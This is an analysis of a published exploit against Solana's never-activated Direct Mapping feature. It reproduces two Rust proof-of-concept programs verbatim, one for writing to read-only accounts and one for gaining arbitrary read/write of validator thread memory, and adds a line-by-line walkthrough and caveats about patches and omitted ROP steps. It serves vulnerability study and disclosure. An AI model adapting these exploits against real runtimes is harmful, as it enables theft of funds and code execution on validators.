Solana Direct Mapping — the primitive, the exploit that failed, and the exploit that did not need a permission

Everything below is Anatomist Security's published proof of concept ("Pwning Solana for Fun and Profit",
2025-06-27), reproduced verbatim as their code, plus the step-by-step reading of it. Two PoCs exist in the
write-up: one that worked on the pre-2023-08-30 tree and stopped working on the hardened one (§2), and the one
they present as final (§3-§5). Their caveats about the final one are theirs and are quoted in §6, not softened.

What is **not** here: a run. Direct Mapping is behind a feature gate that was never activated, so there is no
mainnet bank to fork and no validator to crash; a correct PoC needs a hand-built validator from a source tree
that no longer exists. fix.md §4 explains why the published final PoC cannot execute against the last tree that
carried the code (§5 of it), and no claim is made either way about a run we did not perform.

================================================================================
§1  The primitive in one paragraph
================================================================================

Three attacker-writable accounts are enough. A program can rewrite the `Rc<RefCell<&mut [u8]>>` behind any
`AccountInfo.data` in its own heap; on CPI return the runtime reads that fat pointer, takes its inner address as
`vm_data_addr`, finds the `MemoryRegion` whose virtual range contains that address, and overwrites the region's
`host_addr` with the callee's real data buffer (src.md §2-§3). The region keeps its own length and state. So the
attacker chooses **which account's virtual memory aliases which host buffer**, and the runtime then enforces
bounds and permissions against the wrong pair of numbers.

================================================================================
§2  The first PoC — writable region, read-only victim, and why it died
================================================================================

Their own introductory text: the intuition was to "bypass the memory write authorization checks … by mapping a
writable virtual memory to some account data that should readonly", which "would be sufficient to allow
attackers to steal funds by modifying token program accounts", and it "worked on an older version of Direct
Mapping". Verbatim, their first PoC:

    use std::{
        ptr,
        mem,
        rc::Rc,
        cell::RefCell,
    };
    use solana_program::{
        account_info::AccountInfo,
        instruction::{
            AccountMeta,
            Instruction,
        },
        program::invoke_signed,
        entrypoint::{
            self,
            ProgramResult,
        },
        pubkey::Pubkey,
    };

    entrypoint!(process_instruction);


    // accounts[0] : LEVERAGE account controlled by ATTACKER and owned by EXPLOIT program
    // accounts[1] : VICTIM account ATTACKER wants to modify
    // accounts[2] : BENIGN program that owns VICTIM account ATTACKER wants to modify
    pub fn process_instruction(
        _program_id: &Pubkey,
        accounts: &[AccountInfo],
        _instruction_data: &[u8],
    ) -> ProgramResult {

        // trigger CoW here to prevent future issues
        accounts[0].data.borrow_mut()[10] = 2;

        // copy data pointers to force the following cpi update_caller_account to update incorrect region
        unsafe{
            ptr::copy(
                mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(
                    &accounts[0].data //LEVERAGE
                ),
                mem::transmute(
                    mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(
                        &accounts[1].data //VICTIM
                    )
                ),
                mem::size_of::<Rc<RefCell<&mut [u8]>>>()
            );
        }
        invoke_signed(
            &Instruction::new_with_bincode(
                accounts[2].key.clone(),
                b"",
                vec![
                    AccountMeta::new(accounts[1].key.clone(), false),
                ]
            ),
            &[
                accounts[1].clone(),
            ],
            &[],
        )?;

        // this will write to accounts[1].data due to corrupted region.host_addr
        accounts[0].data.borrow_mut()[10] = 1;
        Ok(())
    }

Execution order, and where each line lands:

    line                                  runtime effect
    accounts[0].data[10] = 2              forces CoW on LEVERAGE so its buffer is a private copy
    ptr::copy(...)                        VICTIM's AccountInfo.data now holds LEVERAGE's fat pointer
    invoke_signed(benign, [VICTIM])       CPI returns; update_caller_account() looks up vm_data_addr,
                                          finds LEVERAGE's region, repoints it at the callee's buffer
    accounts[0].data[10] = 1              a store into LEVERAGE's virtual memory, which now is the
                                          victim's buffer — the write the victim's owner never allowed

On the pre-fix tree this is a direct theft primitive against any account the runtime will hand to a CPI,
including token accounts: authority, amount and delegate are plain bytes at fixed offsets. The only reason it is
not the headline exploit is the permissions.

Why it stopped working, in their words: "once we pulled the latest code, our PoC stopped working", and the patch
that did it was "a mistake where `MemoryRegion` states are not updated properly across CPIs" — PR #32649's
`update_caller_account_perms()`, which re-derives the region after the CPI and resets its state to what the
callee's account actually permits. The pointer confusion is untouched by that reset; only the ability to *use* it
is gated. Hence §3.

================================================================================
§3  The second exploit, step by step
================================================================================

Roles, exactly as they name them:

    SWAP       small attacker-owned buffer (0x100 declared bytes) — the aliasing target
    POINTER    attacker-owned account whose region will later be aimed at arbitrary host memory
    LEVERAGE   large attacker-owned buffer (0x400, later realloc'd) — the region that gets hijacked

The move is to stop trying to defeat permissions (the region keeps its old, permissive state and that is fine,
because it points at attacker-owned memory) and to attack **size** instead: hijack a *large* region onto a
*small* buffer.

Step 1 — make both buffers private, and shrink LEVERAGE so the later arithmetic is simple:

    // Trigger copy-on-write for dedicated buffers
    accounts[leverage_idx].data.borrow_mut()[0] = 1;
    accounts[swap_idx].data.borrow_mut()[0] = 1;

    // Resize LEVERAGE to simplify exploit logic
    accounts[leverage_idx].realloc(1, false)?;

Step 2 — give SWAP LEVERAGE's fat pointer, so the runtime extracts LEVERAGE's `vm_data_addr` while believing it
is building a `CallerAccount` for SWAP:

    unsafe {
        ptr::copy(
            mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(&accounts[leverage_idx].data),
            mem::transmute::<&Rc<RefCell<&mut [u8]>>, *mut u8>(&accounts[swap_idx].data),
            mem::size_of::<Rc<RefCell<&mut [u8]>>>(),
        );
    }

Step 3 — CPI, with SWAP as the only account. The callee may do nothing at all; the damage is in the return path:

    invoke_signed(
        &Instruction::new_with_bincode(
            *program_id,
            b"",
            vec![AccountMeta::new(accounts[swap_idx].key.clone(), false)],
        ),
        &[accounts[swap_idx].clone()],
        &[],
    )?;

Their summary of the effect: "instead of finding SWAP's `MemoryRegion`, it locates LEVERAGE's `MemoryRegion` and
updates LEVERAGE's `MemoryRegion.host_addr` to point to SWAP's buffer."

Step 4 — grow LEVERAGE back, to the maximum account size, so the mismatch is enormous:

    // Resize LEVERAGE back to a larger size for memory scanning
    accounts[leverage_idx].realloc(0xa00000, false)?;

`0xa00000` is `MAX_PERMITTED_DATA_LENGTH` (10 MiB). LEVERAGE's region now claims up to ten megabytes of address
space backed by SWAP's buffer, so the first `0x100` bytes are SWAP and everything after is whatever the host
allocator placed next to it — including, with luck and spraying, the runtime's own `MemoryRegion` array.

Step 5 — walk it, matching a signature of the known VM layout:

    let leverage_data = accounts[leverage_idx].data.borrow_mut();
    let mut scan_ptr = leverage_data.as_ptr().add(0x2840);  // Start OOB scanning

    loop {
        let check_ptr = scan_ptr as u64;

        // Signature matching for MemoryRegion array
        if *((check_ptr + 0x18) as *const u64) == 0x000000040020a238 &&
           *((check_ptr + 0x58) as *const u64) == 0x0000000400202908 &&
           *((check_ptr + 0x98) as *const u64) == 0x000000040020f308 &&
           *((check_ptr + 0xd8) as *const u64) == 0x0000000400000000 {
            // Bingo!
            ...
        }
        ...
    }

Those four constants are `vm_addr` fields of consecutive regions — fixed per transaction layout, which is why
hardcoding them is a legitimate technique here and not a hack.

Step 6 — aim the POINTER account's region at the thread's stack, and mark it writable:

    let thread_mem = (*((data_ptr + 0x48) as *const u64) >> 21) << 21;

    // Overwrite POINTER account's backing buffer pointer (arb_ptr)
    *((data_ptr + 0x490) as *mut u64) = thread_mem;
    // Set memory region state to writable
    *((data_ptr + 0x4b8) as *mut u64) = 1;

From here `accounts[pointer_idx].data` *is* validator thread memory: reads are arbitrary reads, writes are
arbitrary writes, and the return address of the frame the program is running on is inside the range they just
mapped. ROP, then code execution.

================================================================================
§4  The final PoC, verbatim
================================================================================

    use std::{ptr, mem, rc::Rc, cell::RefCell};
    use solana_program::{
        account_info::AccountInfo,
        instruction::{AccountMeta, Instruction},
        program::invoke_signed,
        entrypoint,
        entrypoint::ProgramResult,
        pubkey::Pubkey,
    };

    entrypoint!(process_instruction);

    // accounts[0]: SWAP account controlled by ATTACKER, owned by this EXPLOIT program.
    // accounts[1]: POINTER account whose MemoryRegion will point to an arbitrary address.
    // accounts[6]: LEVERAGE account controlled by ATTACKER, owned by this EXPLOIT program.

    pub fn process_instruction(
        program_id: &Pubkey,
        accounts: &[AccountInfo],
        _instruction_data: &[u8],
    ) -> ProgramResult {
        if accounts.len() == 8 {
            let swap_idx = 0;
            let pointer_idx = 1;
            let leverage_idx = 6;

            // Prepare LEVERAGE and SWAP accounts to set up memory layout
            accounts[leverage_idx].data.borrow_mut()[0] = 1;
            accounts[swap_idx].data.borrow_mut()[0] = 1;

            // Resize LEVERAGE to simplify exploit logic
            accounts[leverage_idx].realloc(1, false)?;

            // Overwrite SWAP's data pointer with LEVERAGE's pointer
            unsafe {
                ptr::copy(
                    mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(&accounts[leverage_idx].data),
                    mem::transmute::<&Rc<RefCell<&mut [u8]>>, *mut u8>(&accounts[swap_idx].data),
                    mem::size_of::<Rc<RefCell<&mut [u8]>>>(),
                );
            }

            // Invoke CPI call to trigger pointer confusion
            invoke_signed(
                &Instruction::new_with_bincode(
                    *program_id,
                    b"",
                    vec![AccountMeta::new(accounts[swap_idx].key.clone(), false)],
                ),
                &[accounts[swap_idx].clone()],
                &[],
            )?;

            // Resize LEVERAGE back to a larger size for memory scanning
            accounts[leverage_idx].realloc(0xa00000, false)?;

            unsafe {
                // Scan memory to locate MemoryRegion structure
                let mut data_ptr = accounts[leverage_idx].data.borrow_mut().as_ptr() as u64 + 0x2840;
                let arb_ptr = accounts[pointer_idx].data.borrow_mut().as_ptr() as u64;

                loop {
                    // Signature matching to reliably identify MemoryRegion
                    if *((data_ptr + 0x18) as *const u64) == 0x000000040020a238 &&
                       *((data_ptr + 0x58) as *const u64) == 0x0000000400202908 &&
                       *((data_ptr + 0x98) as *const u64) == 0x000000040020f308 &&
                       *((data_ptr + 0xd8) as *const u64) == 0x0000000400000000 {

                        let thread_mem = (*((data_ptr + 0x48) as *const u64) >> 21) << 21;

                        // Overwrite POINTER account's backing buffer pointer (arb_ptr)
                        *((data_ptr + 0x490) as *mut u64) = thread_mem;
                        // Set memory region state to writable
                        *((data_ptr + 0x4b8) as *mut u64) = 1;

                        // At this point, arb_ptr (accounts[pointer_idx]) points to arbitrary memory.
                        // ROP chain setup would occur here (omitted).

                        return Ok(());
                    }

                    // Move to next potential MemoryRegion structure
                    data_ptr += (*((data_ptr + 0x08) as *const u64) >> 4) << 4;
                }
            }

            // Note: computation budget exhaustion may be necessary in real-world scenarios
        }

        Ok(())
    }

================================================================================
§5  Their own caveats, verbatim
================================================================================

    Notably, the PoCs shown here is no where near stable enough to launch an attack against an active Solana
    network. Specifically, we haven't implemented account spraying, and also used hardcoded offsets for
    calculating thread stack and ROPgadgets. However, there are well-established approaches in weaponizing such
    PoCs into exploits, and we leave this as an exercise for interested readers.

That is a fair statement of a reachability demo, and it is what the vlog should say out loud: the published code
proves the primitive, not the intrusion. There is no stolen key, no drained account, no validator log to show.

================================================================================
§6  What we did not reproduce, and why the PoC as published cannot run on the last tree
================================================================================

The pointer copy in §3 step 2 and §4 is `data.as_ptr()`-shaped: it replaces the inner VM address in SWAP's
`AccountInfo` with LEVERAGE's. On the tree that contains `check_account_info_pointer()` (merged 2023-08-30,
src.md §5), `from_account_info` compares that inner address against `account_metadata.vm_data_addr` for the
account the CPI instruction names — SWAP's — and returns `SyscallError::InvalidPointer` before a `CallerAccount`
is constructed. `update_caller_account()`, and therefore `region.host_addr.set()`, is never reached.

So the final PoC is a description of the pre-#32649 runtime. It is not a critique of the finder — the write-up is
explicit that the first PoC was killed by a patch — but a reader who copies the code onto a 2023-08-30+ tree will
get `InvalidPointer` and conclude the write-up is wrong. fix.md §4 lays out the two possible explanations and
what would settle it; we did not run either.

The one thing that is reproducible today, cheaply, is the reading: `grep -c direct_mapping` on
`anza-xyz/agave/program-runtime/src/cpi.rs@master` returns 0, and on `solana-labs/solana` it does not.
